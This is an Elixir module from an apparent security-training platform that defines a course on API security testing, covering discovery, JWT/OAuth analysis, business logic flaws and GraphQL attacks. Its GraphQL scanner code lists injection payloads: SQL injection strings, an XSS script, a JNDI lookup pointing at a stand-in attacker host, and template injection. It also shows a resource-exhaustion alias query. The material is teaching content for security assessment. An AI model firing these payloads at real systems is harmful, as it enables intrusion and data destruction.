defmodule PrismaticAcademy.Topics.APISecurityAnalysis do
  @moduledoc """
  API Security Analysis - Comprehensive API Threat Assessment and Hardening

  Master comprehensive API security assessment methodologies combining automated
  scanning, manual testing techniques, and business logic vulnerability discovery
  to secure modern API-driven architectures.

  This advanced topic covers REST, GraphQL, and WebSocket security analysis,
  authentication and authorization bypass techniques, and rate limiting evasion
  methods essential for modern application security.

  ## Advanced Learning Objectives

  - **Comprehensive API Discovery**: Master passive and active API discovery techniques
  - **Authentication Analysis**: Analyze JWT, OAuth, and API key security implementations
  - **Authorization Testing**: Test RBAC, ABAC, and resource-based authorization models
  - **Business Logic Assessment**: Identify and exploit business logic vulnerabilities
  - **Rate Limiting Analysis**: Test and bypass various rate limiting implementations
  - **Data Validation Testing**: Comprehensive input validation and data sanitization testing
  """

  use PrismaticAcademy.Topic

  @topic_config %{
    slug: "api-security-analysis",
    title: "API Security Analysis",
    description:
      "Comprehensive API security assessment combining automated scanning, manual testing, and business logic vulnerability discovery. Master REST, GraphQL, and WebSocket security analysis.",
    category: :security,
    difficulty: :intermediate,
    estimated_duration: 75,
    lab_type: "playbook",
    interconnections: %{
      labs: [
        "api-discovery-scanner",
        "authentication-bypass-lab",
        "authorization-testing-suite",
        "business-logic-analyzer",
        "rate-limiting-evasion-lab",
        "graphql-security-scanner"
      ],
      glossary: [
        "api-security",
        "rest-api",
        "graphql",
        "websocket-security",
        "jwt-tokens",
        "oauth-flows",
        "rate-limiting",
        "business-logic-vulnerabilities"
      ],
      related_topics: [
        "advanced-threat-hunting",
        "social-media-osint",
        "security-assessment-partial-data"
      ],
      prerequisites: [
        "web-application-security",
        "authentication-fundamentals",
        "http-protocol-analysis"
      ]
    },
    content_sections: [
      "api_discovery",
      "authentication_analysis",
      "authorization_testing",
      "business_logic_assessment",
      "rate_limiting_analysis",
      "data_validation_testing",
      "graphql_security",
      "websocket_security"
    ],
    learning_objectives: [
      "Master comprehensive API discovery techniques (passive and active)",
      "Analyze JWT, OAuth, and API key security implementations",
      "Test RBAC, ABAC, and resource-based authorization models",
      "Identify and exploit business logic vulnerabilities in APIs",
      "Test and bypass various rate limiting and throttling mechanisms",
      "Perform comprehensive input validation and data sanitization testing",
      "Analyze GraphQL-specific security vulnerabilities and mitigations",
      "Assess WebSocket security and real-time communication vulnerabilities"
    ],
    evidence_types: [
      "api_inventory",
      "authentication_assessment",
      "authorization_analysis",
      "business_logic_findings",
      "rate_limiting_analysis",
      "vulnerability_validation"
    ],
    success_criteria: %{
      apis_discovered: 10,
      authentication_bypasses_tested: 5,
      authorization_flaws_identified: 3,
      business_logic_vulnerabilities: 2,
      rate_limiting_bypasses_demonstrated: 3,
      comprehensive_report_delivered: true
    }
  }

  register_topic(@topic_config)

  @impl true
  def get_content do
    %{
      api_discovery: %{
        title: "Comprehensive API Discovery and Reconnaissance",
        content: """
        ## Multi-Method API Discovery Framework

        ### Passive Discovery Techniques

        **Documentation Analysis**:
        - Developer documentation scraping and analysis
        - OpenAPI/Swagger specification discovery
        - Postman collection and API testing artifact analysis
        - GitHub repository analysis for API endpoint discovery

        **Traffic Analysis and Monitoring**:
        - Network traffic interception and API endpoint extraction
        - Browser developer tools analysis for AJAX and fetch requests
        - Mobile application traffic analysis using proxy tools
        - Third-party integration analysis through JavaScript inspection

        **Search Engine Intelligence**:
        - Google dorking for API documentation and endpoints
        - GitHub search for API keys, endpoints, and implementation details
        - Stack Overflow and developer forum analysis
        - Technical blog and tutorial analysis for API usage patterns

        ### Active Discovery Techniques

        **Directory and File Enumeration**:
        ```bash
        # Common API path patterns
        api_paths = [
            '/api/v1/', '/api/v2/', '/api/v3/',
            '/rest/', '/restapi/', '/api/',
            '/graphql/', '/graphql-api/',
            '/v1/', '/v2/', '/v3/',
            '/api/docs/', '/docs/', '/swagger/',
            '/api-docs/', '/redoc/'
        ]

        # Common API file patterns
        api_files = [
            'swagger.json', 'openapi.json',
            'api-docs.json', 'api.json',
            'graphql.schema', 'schema.graphql'
        ]
        ```

        **HTTP Method Enumeration**:
        - OPTIONS method analysis for allowed methods discovery
        - HEAD request analysis for endpoint validation
        - Method override testing (X-HTTP-Method-Override headers)
        - Verb tampering for hidden endpoint discovery

        **Parameter Discovery and Analysis**:
        - Parameter pollution and injection testing
        - Hidden parameter discovery through wordlist enumeration
        - Parameter naming convention analysis
        - Mass assignment vulnerability testing

        ### Advanced Discovery Techniques

        **JavaScript Analysis and Reverse Engineering**:
        - Client-side JavaScript analysis for API endpoint discovery
        - Webpack bundle analysis and source map exploitation
        - React/Angular/Vue.js application analysis for API integration points
        - Service worker analysis for cached API requests

        **Mobile Application Analysis**:
        - APK/IPA reverse engineering for API endpoint extraction
        - Certificate pinning bypass for traffic interception
        - Native API call analysis through debugging
        - Deep linking analysis for hidden API functionality

        **API Gateway and Load Balancer Analysis**:
        - Cloud API gateway configuration analysis (AWS API Gateway, Azure APIM)
        - Load balancer rule analysis for backend API discovery
        - CDN configuration analysis for origin API discovery
        - Reverse proxy configuration enumeration

        ## API Documentation and Specification Analysis

        ### OpenAPI/Swagger Analysis Framework

        **Specification Security Review**:
        ```yaml
        openapi_security_checklist:
          authentication:
            - security_schemes_defined
            - global_security_requirements
            - endpoint_security_overrides

          authorization:
            - scope_definitions
            - permission_granularity
            - resource_access_controls

          data_validation:
            - input_schema_definitions
            - response_schema_validation
            - parameter_constraints

          sensitive_data:
            - pii_exposure_risk
            - credential_leakage
            - internal_endpoint_exposure
        ```

        **Common API Documentation Vulnerabilities**:
        - Overly permissive example data containing real credentials
        - Internal API endpoints exposed in public documentation
        - Detailed error message examples revealing implementation details
        - Administrative endpoints documented without proper security warnings

        ### GraphQL Schema Analysis

        **Introspection Query Analysis**:
        ```graphql
        # GraphQL introspection for schema discovery
        query IntrospectionQuery {
          __schema {
            types {
              name
              kind
              fields {
                name
                type {
                  name
                  kind
                }
                args {
                  name
                  type {
                    name
                    kind
                  }
                }
              }
            }
          }
        }
        ```

        **Schema Security Assessment**:
        - Query depth and complexity analysis
        - Mutation operation security review
        - Subscription security and rate limiting analysis
        - Field-level authorization implementation assessment

        ## API Discovery Automation Framework

        ### Custom Discovery Tool Development

        **Multi-Threading and Concurrent Discovery**:
        ```python
        import asyncio
        import aiohttp
        from typing import List, Dict

        class APIDiscoverer:
            def __init__(self, target_domain: str):
                self.target_domain = target_domain
                self.discovered_endpoints = []
                self.session = None

            async def discover_endpoints(self, wordlist: List[str]) -> Dict:
                async with aiohttp.ClientSession() as session:
                    tasks = []
                    for path in wordlist:
                        task = self.test_endpoint(session, f"{self.target_domain}{path}")
                        tasks.append(task)

                    results = await asyncio.gather(*tasks, return_exceptions=True)
                    return self.process_results(results)

            async def test_endpoint(self, session: aiohttp.ClientSession, url: str):
                try:
                    async with session.get(url, timeout=5) as response:
                        return {
                            'url': url,
                            'status': response.status,
                            'headers': dict(response.headers),
                            'content_type': response.headers.get('content-type', ''),
                            'content_length': len(await response.text())
                        }
                except Exception as e:
                    return {'url': url, 'error': str(e)}
        ```

        **Machine Learning-Based Discovery**:
        - Pattern recognition for API endpoint naming conventions
        - Clustering analysis for similar endpoint discovery
        - Natural language processing for documentation analysis
        - Anomaly detection for hidden or unusual endpoints
        """,
        interactive_components: [
          "api_discovery_scanner",
          "endpoint_enumeration_tool",
          "documentation_analyzer"
        ]
      },
      authentication_analysis: %{
        title: "Advanced Authentication Security Analysis",
        content: """
        ## Comprehensive Authentication Mechanism Assessment

        ### JWT (JSON Web Token) Security Analysis

        **JWT Structure and Implementation Analysis**:
        ```javascript
        // JWT structure analysis framework
        function analyzeJWT(token) {
            const parts = token.split('.');
            const header = JSON.parse(atob(parts[0]));
            const payload = JSON.parse(atob(parts[1]));
            const signature = parts[2];

            return {
                header_analysis: {
                    algorithm: header.alg,
                    algorithm_security: assessAlgorithmSecurity(header.alg),
                    key_type: header.kty,
                    critical_parameters: header.crit
                },
                payload_analysis: {
                    issuer: payload.iss,
                    subject: payload.sub,
                    audience: payload.aud,
                    expiration: new Date(payload.exp * 1000),
                    issued_at: new Date(payload.iat * 1000),
                    not_before: new Date(payload.nbf * 1000),
                    custom_claims: extractCustomClaims(payload)
                },
                security_assessment: {
                    signature_verification: verifySignature(token),
                    expiration_check: checkExpiration(payload.exp),
                    timing_attacks: assessTimingVulnerabilities(token),
                    algorithm_confusion: testAlgorithmConfusion(header, signature)
                }
            };
        }
        ```

        **Common JWT Vulnerabilities and Testing**:

        **Algorithm Confusion Attacks**:
        - None algorithm exploitation (alg: "none")
        - Symmetric key confusion (RS256 to HS256 downgrade)
        - Key confusion attacks using public key as HMAC secret
        - Algorithm substitution and signature bypass testing

        **JWT Claims Manipulation**:
        - Privilege escalation through role claim modification
        - User impersonation through subject claim manipulation
        - Authorization bypass through audience claim modification
        - Time-based attacks through expiration claim manipulation

        **JWT Storage and Transmission Security**:
        - Local storage vs. secure cookie analysis
        - XSS vulnerability assessment for token theft
        - MITM attack vulnerability through HTTP transmission
        - Token leakage through referrer headers and logs

        ### OAuth 2.0 and OpenID Connect Analysis

        **OAuth Flow Security Assessment**:

        **Authorization Code Flow Analysis**:
        ```http
        # PKCE (Proof Key for Code Exchange) validation
        GET /authorize?
            response_type=code&
            client_id=CLIENT_ID&
            redirect_uri=REDIRECT_URI&
            scope=SCOPE&
            state=STATE&
            code_challenge=CODE_CHALLENGE&
            code_challenge_method=S256
        ```

        **Common OAuth Vulnerabilities**:
        - Authorization code interception and replay attacks
        - Redirect URI manipulation and open redirect exploitation
        - State parameter bypass and CSRF attack vectors
        - Client authentication bypass and impersonation attacks

        **Implicit Flow Security Issues**:
        - Token leakage through browser history and referrer headers
        - XSS-based token theft vulnerabilities
        - Insufficient redirect URI validation
        - Token lifetime and refresh token security

        **Client Credentials Flow Analysis**:
        - Client authentication security assessment
        - Client secret storage and transmission security
        - Scope restriction and privilege escalation testing
        - Machine-to-machine authentication bypass techniques

        ### API Key and Token-Based Authentication

        **API Key Security Assessment Framework**:

        | Security Aspect | Assessment Criteria | Security Rating |
        |----------------|-------------------|-----------------|
        | **Key Generation** | Randomness, entropy, length | High/Medium/Low |
        | **Key Storage** | Encryption at rest, access controls | Secure/Insecure |
        | **Key Transmission** | HTTPS only, header vs. query parameter | Secure/Insecure |
        | **Key Rotation** | Automatic rotation, revocation mechanisms | Present/Absent |
        | **Key Scoping** | Permission limitations, resource restrictions | Granular/Broad |

        **Advanced API Key Testing Techniques**:
        - Key enumeration and brute force attacks
        - Key leakage through error messages and logs
        - Key privilege escalation and scope manipulation
        - Key replay attacks and session fixation

        ### Multi-Factor Authentication (MFA) Security

        **MFA Implementation Analysis**:
        - TOTP (Time-based One-Time Password) security assessment
        - SMS-based MFA vulnerability analysis (SIM swapping, SS7 attacks)
        - Push notification MFA security evaluation
        - Hardware token and WebAuthn implementation assessment

        **MFA Bypass Techniques and Testing**:
        - Backup code exploitation and enumeration
        - MFA fatigue attacks and social engineering vectors
        - Session riding attacks post-MFA verification
        - MFA implementation logic flaws and race conditions

        ## Advanced Authentication Attack Vectors

        ### Session Management Security

        **Session Token Analysis**:
        ```python
        def analyze_session_security(session_token, cookie_attributes):
            return {
                'entropy_analysis': calculate_entropy(session_token),
                'predictability_test': test_token_predictability(session_token),
                'httponly_flag': cookie_attributes.get('httponly', False),
                'secure_flag': cookie_attributes.get('secure', False),
                'samesite_attribute': cookie_attributes.get('samesite', 'None'),
                'expiration_policy': analyze_expiration(cookie_attributes),
                'session_fixation_vulnerable': test_session_fixation(),
                'concurrent_session_limit': test_concurrent_sessions()
            }
        ```

        **Session Hijacking and Fixation Testing**:
        - Session token entropy and predictability analysis
        - Session fixation vulnerability assessment
        - Cross-site request forgery (CSRF) protection testing
        - Session timeout and expiration policy evaluation

        ### Biometric and Advanced Authentication

        **Biometric Authentication Security**:
        - Biometric template storage and encryption analysis
        - Liveness detection bypass techniques
        - Biometric spoofing and presentation attack testing
        - Privacy and data protection compliance assessment

        **Certificate-Based Authentication**:
        - Client certificate validation and revocation checking
        - Certificate authority trust chain analysis
        - Certificate pinning implementation assessment
        - Mutual TLS (mTLS) configuration security review
        """,
        interactive_components: [
          "jwt_security_analyzer",
          "oauth_flow_tester",
          "session_security_scanner"
        ]
      },
      business_logic_assessment: %{
        title: "Business Logic Vulnerability Assessment",
        content: """
        ## Advanced Business Logic Testing Framework

        ### Business Logic Vulnerability Categories

        **Workflow and Process Manipulation**:
        - Multi-step process bypass and step skipping vulnerabilities
        - State transition manipulation and unauthorized state changes
        - Approval workflow bypass and privilege escalation
        - Time-based workflow manipulation and race condition exploitation

        **Financial and Transaction Logic Flaws**:
        - Price manipulation and discount abuse vulnerabilities
        - Quantity and inventory manipulation attacks
        - Currency conversion and calculation bypass techniques
        - Payment processing logic flaws and double-spending attacks

        **Access Control and Permission Logic**:
        - Horizontal privilege escalation through user ID manipulation
        - Vertical privilege escalation through role and permission bypass
        - Resource access control bypass and unauthorized data access
        - Multi-tenant isolation bypass and data leakage

        ### Systematic Business Logic Testing Methodology

        **Requirements Analysis and Threat Modeling**:
        ```yaml
        business_logic_analysis:
          functional_requirements:
            - user_registration_process
            - authentication_workflow
            - authorization_mechanisms
            - transaction_processing
            - data_validation_rules

          security_requirements:
            - access_control_policies
            - data_protection_measures
            - audit_logging_requirements
            - compliance_obligations

          threat_modeling:
            - attacker_profiles
            - attack_vectors
            - asset_identification
            - risk_assessment
        ```

        **Test Case Development Framework**:

        **Positive vs. Negative Testing**:
        - Positive testing: Verify expected functionality works correctly
        - Negative testing: Verify system handles invalid inputs appropriately
        - Edge case testing: Test boundary conditions and limit values
        - Abuse case testing: Test malicious user scenarios and attacks

        **State-Based Testing Methodology**:
        ```python
        class BusinessLogicTester:
            def __init__(self, api_client):
                self.client = api_client
                self.state_machine = {}
                self.test_scenarios = []

            def map_application_states(self):
                # Map all possible application states and transitions
                return {
                    'user_states': ['anonymous', 'registered', 'verified', 'premium'],
                    'order_states': ['cart', 'checkout', 'paid', 'shipped', 'delivered'],
                    'account_states': ['active', 'suspended', 'locked', 'deleted']
                }

            def test_state_transitions(self, start_state, target_state):
                'Test unauthorized state transitions'
                try:
                    # Attempt direct state transition bypass
                    result = self.client.update_state(target_state)
                    if result.success and not self.is_valid_transition(start_state, target_state):
                        return {'vulnerability': 'unauthorized_state_transition',
                               'severity': 'high'}
                except Exception as e:
                    return self.analyze_error_response(e)

            def test_workflow_bypass(self, workflow_steps):
                'Test multi-step workflow bypass vulnerabilities'
                for i, step in enumerate(workflow_steps[1:], 1):
                    # Attempt to skip to later workflow steps
                    bypass_result = self.attempt_step_skip(workflow_steps[0], step)
                    if bypass_result['bypassed']:
                        yield {
                            'vulnerability': 'workflow_step_bypass',
                            'skipped_steps': workflow_steps[1:i],
                            'severity': 'medium'
                        }
        ```

        ### Advanced Business Logic Attack Techniques

        **Race Condition Exploitation**:
        - Concurrent request analysis and timing attack development
        - Time-of-check to time-of-use (TOCTOU) vulnerability testing
        - Database transaction isolation level assessment
        - Distributed system consistency violation testing

        **Economic Logic Manipulation**:
        - Discount stacking and coupon abuse testing
        - Loyalty point manipulation and reward gaming
        - Subscription billing bypass and payment evasion
        - Refund and chargeback abuse scenario testing

        **Data Validation Bypass Techniques**:
        - Client-side validation bypass and server-side enforcement testing
        - Input sanitization bypass using encoding and obfuscation
        - Business rule enforcement bypass through parameter manipulation
        - Data type confusion and serialization vulnerability exploitation

        ### Business Logic Testing Tools and Automation

        **Custom Testing Framework Development**:
        ```python
        import asyncio
        import itertools
        from typing import List, Dict, Any

        class BusinessLogicFuzzer:
            def __init__(self, api_endpoints: List[str]):
                self.endpoints = api_endpoints
                self.test_vectors = self.generate_test_vectors()
                self.results = []

            def generate_test_vectors(self) -> List[Dict]:
                'Generate comprehensive test vectors for business logic testing'
                vectors = []

                # Boundary value testing vectors
                numeric_boundaries = [-1, 0, 1, 999999999, -999999999]
                string_boundaries = ["", "a", "a"*1000, "a"*10000]
                boolean_values = [True, False, None, "true", "false", 1, 0]

                # Workflow manipulation vectors
                workflow_vectors = self.generate_workflow_manipulation_vectors()

                # State transition vectors
                state_vectors = self.generate_state_transition_vectors()

                return vectors + workflow_vectors + state_vectors

            async def execute_business_logic_tests(self) -> Dict[str, Any]:
                'Execute comprehensive business logic testing suite'
                tasks = []
                for endpoint in self.endpoints:
                    for vector in self.test_vectors:
                        task = self.test_endpoint_with_vector(endpoint, vector)
                        tasks.append(task)

                results = await asyncio.gather(*tasks, return_exceptions=True)
                return self.analyze_test_results(results)

            def detect_logic_flaws(self, response_data: Dict) -> List[Dict]:
                'Analyze responses for business logic vulnerabilities'
                flaws = []

                # Detect unauthorized access
                if response_data.get('status_code') == 200 and 'unauthorized' in response_data.get('test_type', ''):
                    flaws.append({
                        'type': 'unauthorized_access',
                        'severity': 'high',
                        'description': 'Unauthorized access granted to restricted resource'
                    })

                # Detect privilege escalation
                if self.detect_privilege_escalation(response_data):
                    flaws.append({
                        'type': 'privilege_escalation',
                        'severity': 'critical',
                        'description': 'User gained unauthorized elevated privileges'
                    })

                # Detect workflow bypass
                if self.detect_workflow_bypass(response_data):
                    flaws.append({
                        'type': 'workflow_bypass',
                        'severity': 'medium',
                        'description': 'Multi-step workflow bypassed inappropriately'
                    })

                return flaws
        ```

        **Machine Learning-Based Logic Flaw Detection**:
        - Anomaly detection for unusual API response patterns
        - Classification algorithms for vulnerability pattern recognition
        - Natural language processing for error message analysis
        - Behavioral analysis for user interaction pattern assessment

        ## Business Logic Vulnerability Case Studies

        ### E-Commerce Application Vulnerabilities

        **Price Manipulation Case Study**:
        ```json
        {
          "vulnerability_type": "price_manipulation",
          "attack_scenario": {
            "step_1": "Add item to cart with normal price",
            "step_2": "Modify request to change price parameter",
            "step_3": "Complete purchase with manipulated price",
            "impact": "Financial loss, inventory discrepancies"
          },
          "mitigation": {
            "server_side_price_validation": true,
            "signed_price_tokens": true,
            "audit_logging": true,
            "real_time_monitoring": true
          }
        }
        ```

        **Loyalty Point Gaming**:
        - Referral program abuse and fake account creation
        - Point multiplication through race condition exploitation
        - Point transfer manipulation and unauthorized accumulation
        - Reward redemption bypass and double-spending attacks

        ### Financial Application Logic Flaws

        **Banking Transaction Manipulation**:
        - Negative balance creation through concurrent transactions
        - Transfer amount manipulation and decimal precision attacks
        - Currency conversion rate manipulation and arbitrage exploitation
        - Account closure bypass with pending transaction completion

        **Investment Platform Vulnerabilities**:
        - Trade execution timing manipulation and front-running attacks
        - Portfolio balance manipulation through calculation errors
        - Dividend distribution bypass and unauthorized payment collection
        - Risk assessment bypass and leverage manipulation
        """,
        interactive_components: [
          "business_logic_tester",
          "workflow_analyzer",
          "state_transition_mapper"
        ]
      },
      graphql_security: %{
        title: "GraphQL Security Analysis and Testing",
        content: """
        ## Comprehensive GraphQL Security Assessment Framework

        ### GraphQL-Specific Vulnerability Categories

        **Query Complexity and Depth Attacks**:
        - Deeply nested query attacks for resource exhaustion
        - Circular query attacks using recursive type relationships
        - Query complexity calculation bypass techniques
        - Batch query abuse for amplified resource consumption

        **Introspection-Based Information Disclosure**:
        - Schema introspection for sensitive field discovery
        - Type system analysis for data model reconstruction
        - Directive analysis for custom security implementation discovery
        - Mutation analysis for write operation capability assessment

        **Authorization and Access Control Flaws**:
        - Field-level authorization bypass techniques
        - Object-level authorization manipulation attacks
        - Nested resource access control bypass methods
        - Query batching for authorization rule evasion

        ### Advanced GraphQL Testing Methodology

        **Schema Analysis and Reconnaissance**:
        ```graphql
        # Comprehensive introspection query
        query ComprehensiveIntrospection {
          __schema {
            queryType { name }
            mutationType { name }
            subscriptionType { name }
            types {
              ...FullType
            }
            directives {
              name
              description
              locations
              args {
                ...InputValue
              }
            }
          }
        }

        fragment FullType on __Type {
          kind
          name
          description
          fields(includeDeprecated: true) {
            name
            description
            args {
              ...InputValue
            }
            type {
              ...TypeRef
            }
            isDeprecated
            deprecationReason
          }
          inputFields {
            ...InputValue
          }
          interfaces {
            ...TypeRef
          }
          enumValues(includeDeprecated: true) {
            name
            description
            isDeprecated
            deprecationReason
          }
          possibleTypes {
            ...TypeRef
          }
        }

        fragment InputValue on __InputValue {
          name
          description
          type { ...TypeRef }
          defaultValue
        }

        fragment TypeRef on __Type {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
                ofType {
                  kind
                  name
                  ofType {
                    kind
                    name
                    ofType {
                      kind
                      name
                      ofType {
                        kind
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
        ```

        **Query Complexity Analysis Framework**:
        ```python
        class GraphQLComplexityAnalyzer:
            def __init__(self, schema_info: Dict):
                self.schema = schema_info
                self.max_depth = 10
                self.max_complexity = 1000
                self.field_costs = self.calculate_field_costs()

            def analyze_query_complexity(self, query: str) -> Dict:
                'Analyze GraphQL query for complexity and resource usage'
                parsed_query = self.parse_graphql_query(query)

                return {
                    'depth_analysis': self.calculate_query_depth(parsed_query),
                    'complexity_score': self.calculate_complexity_score(parsed_query),
                    'field_count': self.count_requested_fields(parsed_query),
                    'circular_references': self.detect_circular_queries(parsed_query),
                    'resource_estimation': self.estimate_resource_usage(parsed_query),
                    'security_assessment': self.assess_security_risks(parsed_query)
                }

            def generate_malicious_queries(self) -> List[str]:
                'Generate queries designed to test security boundaries'
                malicious_queries = []

                # Generate deeply nested queries
                for depth in range(5, 50, 5):
                    nested_query = self.generate_nested_query(depth)
                    malicious_queries.append(nested_query)

                # Generate high-complexity queries
                for complexity in range(100, 10000, 500):
                    complex_query = self.generate_complex_query(complexity)
                    malicious_queries.append(complex_query)

                # Generate circular reference queries
                circular_queries = self.generate_circular_queries()
                malicious_queries.extend(circular_queries)

                return malicious_queries

            def test_rate_limiting(self, endpoint: str) -> Dict:
                'Test GraphQL-specific rate limiting implementations'
                results = {
                    'query_based_limiting': self.test_query_rate_limits(endpoint),
                    'complexity_based_limiting': self.test_complexity_limits(endpoint),
                    'depth_based_limiting': self.test_depth_limits(endpoint),
                    'batch_request_limiting': self.test_batch_limits(endpoint)
                }
                return results
        ```

        **Authorization Testing Framework**:

        **Field-Level Authorization Testing**:
        - Sensitive field enumeration through introspection analysis
        - Field access attempt with insufficient privileges
        - Nested field authorization bypass through query manipulation
        - Fragment-based authorization bypass techniques

        **Object-Level Authorization Testing**:
        ```graphql
        # Test object-level authorization bypass
        query UnauthorizedObjectAccess($userId: ID!) {
          user(id: $userId) {
            id
            email
            sensitiveData {
              ssn
              creditCardNumber
              personalNotes
            }
            privateMessages {
              id
              content
              recipient {
                email
                sensitiveData {
                  phone
                  address
                }
              }
            }
          }
        }
        ```

        **Mutation Security Testing**:
        - Mass assignment vulnerability testing through input manipulation
        - State manipulation testing through unauthorized mutations
        - Transaction integrity testing with concurrent mutations
        - File upload security testing through GraphQL mutations

        ### GraphQL-Specific Attack Vectors

        **Alias-Based Attacks**:
        ```graphql
        # Alias abuse for resource exhaustion
        query AliasAbuse {
          user1: user(id: "1") { ...UserFields }
          user2: user(id: "2") { ...UserFields }
          user3: user(id: "3") { ...UserFields }
          # ... repeat for hundreds of aliases
          user1000: user(id: "1000") { ...UserFields }
        }

        fragment UserFields on User {
          id
          posts {
            comments {
              author {
                posts {
                  comments {
                    # Deep nesting combined with aliases
                    author { id email }
                  }
                }
              }
            }
          }
        }
        ```

        **Batch Query Exploitation**:
        - Resource exhaustion through large batch requests
        - Authorization bypass through batch query mixing
        - Rate limiting evasion using batch request distribution
        - Error information disclosure through batch query analysis

        **Subscription Security Testing**:
        - WebSocket connection hijacking and manipulation
        - Subscription enumeration and unauthorized data access
        - Real-time data leakage through subscription abuse
        - Resource exhaustion through subscription DoS attacks

        ### GraphQL Security Testing Tools and Automation

        **Custom GraphQL Security Scanner**:
        ```python
        import asyncio
        import aiohttp
        import json
        from typing import List, Dict, Any

        class GraphQLSecurityScanner:
            def __init__(self, graphql_endpoint: str):
                self.endpoint = graphql_endpoint
                self.schema = None
                self.vulnerabilities = []

            async def comprehensive_security_scan(self) -> Dict[str, Any]:
                'Execute comprehensive GraphQL security assessment'

                # Phase 1: Schema Discovery and Analysis
                schema_info = await self.discover_schema()

                # Phase 2: Introspection-based Information Gathering
                introspection_results = await self.analyze_introspection()

                # Phase 3: Query Complexity and Depth Testing
                complexity_results = await self.test_query_complexity()

                # Phase 4: Authorization and Access Control Testing
                authz_results = await self.test_authorization()

                # Phase 5: Injection and Input Validation Testing
                injection_results = await self.test_injection_vulnerabilities()

                # Phase 6: Rate Limiting and DoS Testing
                dos_results = await self.test_dos_vulnerabilities()

                return {
                    'schema_analysis': schema_info,
                    'introspection_findings': introspection_results,
                    'complexity_vulnerabilities': complexity_results,
                    'authorization_flaws': authz_results,
                    'injection_vulnerabilities': injection_results,
                    'dos_vulnerabilities': dos_results,
                    'overall_risk_assessment': self.calculate_risk_score()
                }

            async def test_injection_vulnerabilities(self) -> List[Dict]:
                'Test for various injection vulnerabilities in GraphQL'
                injection_tests = [
                    self.test_sql_injection(),
                    self.test_nosql_injection(),
                    self.test_ldap_injection(),
                    self.test_command_injection(),
                    self.test_xss_in_responses()
                ]

                results = await asyncio.gather(*injection_tests)
                return [result for result in results if result['vulnerable']]

            def generate_injection_payloads(self, field_type: str) -> List[str]:
                'Generate context-aware injection payloads'
                if field_type == 'String':
                    return [
                        "'; DROP TABLE users; --",
                        "' OR '1'='1' --",
                        "<script>alert('XSS')</script>",
                        "${jndi:ldap://attacker.com/exploit}",
                        "{{7*7}}",  # Template injection
                    ]
                elif field_type == 'Int':
                    return [
                        "1 OR 1=1",
                        "1; DROP TABLE users; --",
                        "-1 UNION SELECT * FROM users",
                    ]
                elif field_type == 'Boolean':
                    return [
                        "true AND (SELECT COUNT(*) FROM users) > 0",
                        "false OR true"
                    ]
                return []
        ```

        **Machine Learning-Based GraphQL Analysis**:
        - Pattern recognition for malicious query identification
        - Anomaly detection for unusual query patterns
        - Natural language processing for schema analysis
        - Behavioral analysis for query complexity assessment
        """,
        interactive_components: [
          "graphql_introspection_analyzer",
          "query_complexity_calculator",
          "graphql_security_scanner"
        ]
      }
    }
  end

  @impl true
  def get_exercises do
    [
      %{
        id: "comprehensive-api-discovery",
        title: "Multi-Method API Discovery Challenge",
        description:
          "Discover APIs using passive reconnaissance, active enumeration, and documentation analysis",
        type: "reconnaissance",
        estimated_duration: 25,
        success_criteria: %{
          apis_discovered: 15,
          documentation_analyzed: true,
          passive_techniques_used: 5,
          active_enumeration_completed: true
        }
      },
      %{
        id: "jwt-security-assessment",
        title: "JWT Implementation Security Analysis",
        description:
          "Analyze JWT implementations for algorithm confusion, claim manipulation, and storage vulnerabilities",
        type: "authentication_analysis",
        estimated_duration: 20,
        success_criteria: %{
          algorithm_attacks_tested: 4,
          claim_manipulation_attempted: true,
          storage_security_assessed: true,
          vulnerabilities_documented: true
        }
      },
      %{
        id: "business-logic-vulnerability-hunt",
        title: "Advanced Business Logic Testing",
        description:
          "Identify business logic flaws through workflow analysis and state manipulation testing",
        type: "logic_testing",
        estimated_duration: 30,
        success_criteria: %{
          workflow_bypasses_found: 2,
          state_manipulations_tested: 5,
          race_conditions_identified: 1,
          logic_flaws_documented: true
        }
      },
      %{
        id: "graphql-security-deep-dive",
        title: "GraphQL Security Assessment",
        description:
          "Comprehensive GraphQL security testing including introspection, complexity, and injection attacks",
        type: "graphql_testing",
        estimated_duration: 25,
        success_criteria: %{
          schema_introspected: true,
          complexity_attacks_tested: 3,
          injection_vulnerabilities_found: 2,
          authorization_bypasses_attempted: 4
        }
      }
    ]
  end

  @impl true
  def get_interactive_components do
    %{
      api_discovery_scanner: %{
        type: "liveview_component",
        component: "APIDiscoveryScanner",
        props: %{
          discovery_methods: ["passive", "active", "documentation"],
          automation_level: "advanced",
          concurrent_scanning: true,
          result_analysis: "automated"
        }
      },
      jwt_security_analyzer: %{
        type: "alpine_component",
        component: "JWTSecurityAnalyzer",
        props: %{
          attack_vectors: ["algorithm_confusion", "claim_manipulation", "signature_bypass"],
          analysis_depth: "comprehensive",
          real_time_testing: true
        }
      },
      business_logic_tester: %{
        type: "liveview_component",
        component: "BusinessLogicTester",
        props: %{
          test_categories: ["workflow", "state_management", "authorization", "race_conditions"],
          automation_framework: true,
          custom_test_development: true
        }
      },
      graphql_security_scanner: %{
        type: "alpine_component",
        component: "GraphQLSecurityScanner",
        props: %{
          introspection_analysis: true,
          complexity_testing: true,
          injection_testing: true,
          authorization_bypass: true
        }
      }
    }
  end

  @impl true
  def get_assessments do
    [
      %{
        id: "comprehensive_api_security_assessment",
        title: "Enterprise API Security Audit",
        type: "comprehensive_assessment",
        scenario: %{
          context: "Large-scale API ecosystem security assessment",
          time_limit: 240,
          multiple_api_types: true,
          business_logic_focus: true
        },
        evaluation: %{
          discovery_completeness: 0.25,
          vulnerability_identification: 0.30,
          business_logic_analysis: 0.25,
          risk_assessment_quality: 0.20
        }
      },
      %{
        id: "graphql_security_specialization",
        title: "GraphQL Security Expert Assessment",
        type: "specialization_test",
        focus_areas: [
          "schema_analysis",
          "query_complexity_exploitation",
          "authorization_bypass",
          "injection_vulnerability_discovery"
        ],
        evaluation: %{
          technical_depth: 0.4,
          practical_exploitation: 0.35,
          mitigation_recommendations: 0.25
        }
      }
    ]
  end
end
